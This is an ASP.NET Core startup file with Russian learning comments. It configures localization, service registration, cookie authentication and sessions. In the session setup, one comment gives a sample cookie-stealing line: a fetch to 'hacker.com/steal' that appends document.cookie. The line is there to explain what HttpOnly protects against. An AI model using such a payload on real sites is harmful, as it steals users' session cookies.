
//using Microsoft.AspNetCore.Mvc;

using FaceApp2.services;
using FaceApp2.wwwroot;
using Microsoft.AspNetCore.Authentication;
using Microsoft.AspNetCore.Authentication.Cookies;
using Microsoft.AspNetCore.Authentication.JwtBearer;
using Microsoft.AspNetCore.Localization;
using Microsoft.Extensions.Caching.Memory;
using Microsoft.Extensions.Configuration;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Logging;
using Microsoft.Extensions.Options;
using Microsoft.IdentityModel.Tokens;
using OfficeOpenXml.FormulaParsing.LexicalAnalysis;
using System;
using System.Globalization;
using System.Net;
using static Microsoft.IO.RecyclableMemoryStreamManager;

namespace FaceApp2
{
    public class Program
    {
        public static void Main(string[] args)
        {
            Console.WriteLine("Приложение запущено уци! Версия FaceGlow4");

            var builder = WebApplication.CreateBuilder(args);
            // В ASP.NET Core работает Dependency Injection (DI), который автоматически передаёт зарегистрированные сервисы в конструкторы контроллеров (и других классов).

            builder.Logging.AddConsole();

            // Add services to the container.
            builder.Services.AddControllersWithViews();

            builder.Services.AddMemoryCache(); // Добавляем MemoryCache

            builder.Services.AddLocalization(options => options.ResourcesPath = "Sources"); // Добавляем локализацию и указываем папку с ресурсами

            builder.Services.AddControllersWithViews().AddViewLocalization(); // ЭТО РЕГИСТРИРУЕТ IViewLocalizer



            // Хотя cookie для культуры устанавливается правильно, приложение не использует его автоматически для локализации.
            // Поэтому надо настроить middleware для обработки культуры в ASP.NET Core. Щас сделаем настройку поддержки культур 
            builder.Services.Configure<RequestLocalizationOptions>(options =>
            {
                var supportedCultures = new[]
                {
                    new CultureInfo("en"),
                    new CultureInfo("ru")
                    // добавьте другие культуры по необходимости
                };

                options.DefaultRequestCulture = new RequestCulture("en");
                options.SupportedCultures = supportedCultures;
                options.SupportedUICultures = supportedCultures;

                options.RequestCultureProviders = new List<IRequestCultureProvider>
                {
                    new CookieRequestCultureProvider(),
                    new QueryStringRequestCultureProvider(),
                    new AcceptLanguageHeaderRequestCultureProvider()
                };
            });

            // Регистрируем конфигурацию DatabaseSettingsService
            builder.Services.Configure<DatabaseSettingsService>(builder.Configuration.GetSection("ConnectionStrings")); // Секция из appsettings.json
            builder.Services.Configure<VideoLinksSettingServise>(builder.Configuration.GetSection("VideoLinksSettingServise")); // Секция из appsettings.json
            

            builder.Services.AddScoped<SendCodeOnMale>(); // Регистрируем генерацию кода. ASP.NET Core автоматически внедрит IMemoryCache в конструктор SendCodeOnMale
                                                          // Ведь IMemoryCache уже зарегистрирован в DI-контейнере по умолчанию. DI сделает это за тебя автоматически. 
            builder.Services.AddScoped<MyDatabaseService>(); //Регистрируем MyDatabaseService(если он зависит от конфигурации)  Или Transient/Singleton, в зависимости от логики


            builder.Services.AddHttpContextAccessor();  // теперь контейнер DI сможет найти и предоставить IHttpContextAccessor вашему CultureService

            builder.Services.AddScoped<CultureService>(provider =>
            {
                var logger = provider.GetRequiredService<ILogger<CultureService>>();
                var httpContextAccessor = provider.GetRequiredService<IHttpContextAccessor>(); // Добавляем логгер
                return new CultureService(httpContextAccessor, logger);
            }); // Сервис для управления культурой (локализацией) приложения. 


            // builder.Services.AddSingleton<GenerateJWTtokenService>(); если сервис не будет иметь состояния то быть синглтоном(Сервис не хранит данных между вызовами методов)
            // Scoped создаёт один экземпляр на HTTP-запрос.
            // Singleton создаёт один экземпляр на всё время работы приложения. состояние сохраняется между запросами. В моем случае подходят оба. 
            // Transient – новый экземпляр каждый раз, когда сервис запрашивается. (даже в рамках одного HTTP-запроса).
            // в рамках одного HTTP-запроса сервис с жизненным циклом Scoped можно вызывать много раз, но экземпляр останется тем же самым. Тип если там поле интовое, 
            // и условный метод GetNext() который увеличивает значение на 1, то с AddScoped счетчик с каждым вызовом метода будет расти, а с Transient сбрасываться

            builder.Services.AddScoped<UserPreferencesService>(provider =>
            {
                var dbService = provider.GetRequiredService<MyDatabaseService>(); // Получаем строку подключения из секции ConnectionStrings
                var logger = provider.GetRequiredService<ILogger<UserPreferencesService>>(); // Добавляем логгер
                //var accountService = provider.GetRequiredService<AccountService>(); // Добавляем логгер
                // классической проблемы программирования, которая называется Циклическая зависимость (Circular Dependency).Простыми словами: ты создал ситуацию "Курица и Яйцо".
                // DI-контейнер (Dependency Injection) входит в бесконечный цикл: Дай мне AccountService" -> "Ок, но мне нужен UserPreferencesService" -> "Ок, но ему нужен AccountService" -> "Ок, но..."
                return new UserPreferencesService(dbService.GetConnectionString(), logger); // Возвращаем новый экземпляр UserPreferencesService с нужными параметрами
            });

            // вот, и теперь Теперь MyDatabaseService и SendCodeOnMale доступны для внедрения
            builder.Services.AddScoped<AccountService>(provider =>
            {
                var dbService = provider.GetRequiredService<MyDatabaseService>();
                var sendCodeService = provider.GetRequiredService<SendCodeOnMale>();
                var logger = provider.GetRequiredService<ILogger<AccountService>>(); // Добавляем логгер
                var userpreferencesservice = provider.GetRequiredService<UserPreferencesService>();
                var cache = provider.GetRequiredService<IMemoryCache>();

                return new AccountService(cache, dbService.GetConnectionString(), sendCodeService, logger, userpreferencesservice);
            }); // Регистрируем наш сервис по управлению аккаунтом(регистр, логин, удаление и.т.д.) (передаём строку подключения через MyDatabaseService)


            builder.Services.AddScoped<VideoService>(provider =>
            {
                var logger = provider.GetRequiredService<ILogger<VideoService>>();
                var settings = provider.GetRequiredService<IOptions<VideoLinksSettingServise>>();
                return new VideoService(settings, logger);
            });

            // VideoServise
            //Configure — для настроек Привязывает секцию конфигурации(например, из appsettings.json) к классу-модели и регистрирует её как IOptions<T>.
            // AddScoped - для сервисов Регистрирует класс в DI-контейнере с указанным временем жизни (Scoped, Transient, Singleton).

            builder.Services.AddScoped<AdminActionsService>(provider =>
            {
                var dbService = provider.GetRequiredService<MyDatabaseService>();
                var logger = provider.GetRequiredService<ILogger<AdminActionsService>>(); // Добавляем логгер

                return new AdminActionsService(dbService.GetConnectionString(), logger);
            }); // Регистрируем наш сервис по управлению аккаунтом(регистр, логин, удаление и.т.д.) (передаём строку подключения через MyDatabaseService)


            builder.Services.AddAuthorization();
            builder.Services.AddAuthentication(CookieAuthenticationDefaults.AuthenticationScheme).AddCookie(options =>  // Аутентификационные куки — для проверки входа и ролей
            {
                options.LoginPath = "/Auth/Login"; // Сессионные и аутентификационные куки работают вместе, но отвечают за разные задачи. 
                options.Cookie.HttpOnly = true;    // Данные аутент. куки в самой куке. проверяются первыми. Определяют, авторизован ли пользователь. Без них [Authorize] не будет работать.
                options.Cookie.IsEssential = true; // В данные сессионной куки на сервере, Используются после аутентификации. Хранят дополнительные данные(дарк  тема, настройки UI).
            }); 


            // // Добавляем сервис сессий (хранилище в памяти по умолчанию)
            builder.Services.AddSession(options =>  // Для реализации сессии в ASP.NET Core фреймворк предоставляет встроенные механизмы.
            {
                options.IdleTimeout = TimeSpan.FromMinutes(20); // Время жизни сессии
                options.Cookie.HttpOnly = true; // Защита от XSS.  Если кука не видна HttpOnly работает. Если видна то где то в коде HttpOnly переопределяется.
                // Браузер автоматически прикрепляет куки в хэдер, даже если HttpOnly=true. Это нормально и не означает уязвимость, а просто инфа.
                // Чтоб проверить, доступна ли кука для JS надо ввести в консоль console.log(document.cookie) и если тут кука появилась(ОДИН В ОДИН) что и в Network, то это БЭД. 
                // Ну а если чуть другая запись, то вроде норм(мб скрыта), а если ваще её нет, то норм. Короче если Кука .AspNetCore.Session в Application/Network, но не в document.cookie это норм. 
                // Чтоб тип получил куку из Network ему нужно: Физдоступ к моему кому(открыть DevTools) или перехватить трафик(если сайт без HTTPS). А так для вредоный js его не прочитает
                // fetch('https://hacker.com/steal?cookie=' + document.cookie); вот вредоносный код.
                options.Cookie.IsEssential = true; // Обязательная кука
            });

            

            var app = builder.Build();

            // КРИТИЧЕСКИ ВАЖНЫЙ ПОРЯДОК:
            // 1. Сначала ваш кастомный middleware
            //app.UseMiddleware<CultureOverrideMiddleware>();

            // 2. Потом стандартная локализация
            app.UseRequestLocalization();

            // 3. Остальные middleware

            // Middleware с английского буквально переводится как: "Middle" — середина, промежуточный "Ware" — ПО (как в "software", "hardware"). Код-прослойка между запросом и ответом.
            // это фильтр, который перехватывает каждый запрос до того, как он дойдёт до контроллера, и / или после, когда контроллер уже вернул ответ.
            // Оно может: проверить (токен, язык, права), изменить (например, заголовки, тело), логировать, перенаправлять или вообще не пускать дальше.
            // это пример Middleware. Это не кэш, а скорее "цепочка фильтров" для запросов. Middleware-глобально(все запросы). Атрибуты(Authorize)-конкретные контроллеры/методы
            // Запрос → Middleware 1 → Middleware 2 → Контроллер → Middleware 2 → Middleware 1 → Ответ. 
            app.UseAuthentication(); // Сначала аутентификация потом сессии(UseSession)  для порядка Middleware это критично!
            app.UseAuthorization();   // Обязательно для [Authorize]. активирует проверку атрибутов [Authorize]
            app.UseStaticFiles(); // Отдаёт статические файлы(CSS, JS, изображения) из папки wwwroot
            app.UseSession();     // Включает поддержку сессий. Добавляет HttpContext.Session
            // Ошибка: Если поставить UseSession() до UseStaticFiles(), сессии будут пытаться обрабатывать запросы к CSS/JS (это лишняя нагрузка).

            app.MapControllerRoute( name: "default", pattern: "{controller=Video}/{action=DownloadVideo}"); // Это Endpoint Middleware, маршрутизирует запросы к контроллерам.
            app.Run();

            //Если клиентская часть — React(Vite или другой SPA - фреймворк) Легко интегрируется с мобильными приложениями, если они появятся в будущем. 
            // Бэкенд (ASP.NET):  Генерирует JWT при логине. Проверяет токен в заголовке Authorization: Bearer<token>.
            // Фронтенд(React):  Сохраняет JWT в httpOnly-куках(безопаснее) или localStorage(проще, но риск XSS). При каждом запросе добавляет токен в заголовок.

            //Итоговые рекомендации Если проект полностью на React → JWT. Если проект на Razor Pages → Cookie. Если гибрид(React +Razor Pages) → JWT для API + Cookie для SSR.
            //Совет: Для SPA лучше всё же использовать JWT в httpOnly - куках(а не в localStorage), чтобы избежать XSS.


        }


    }
}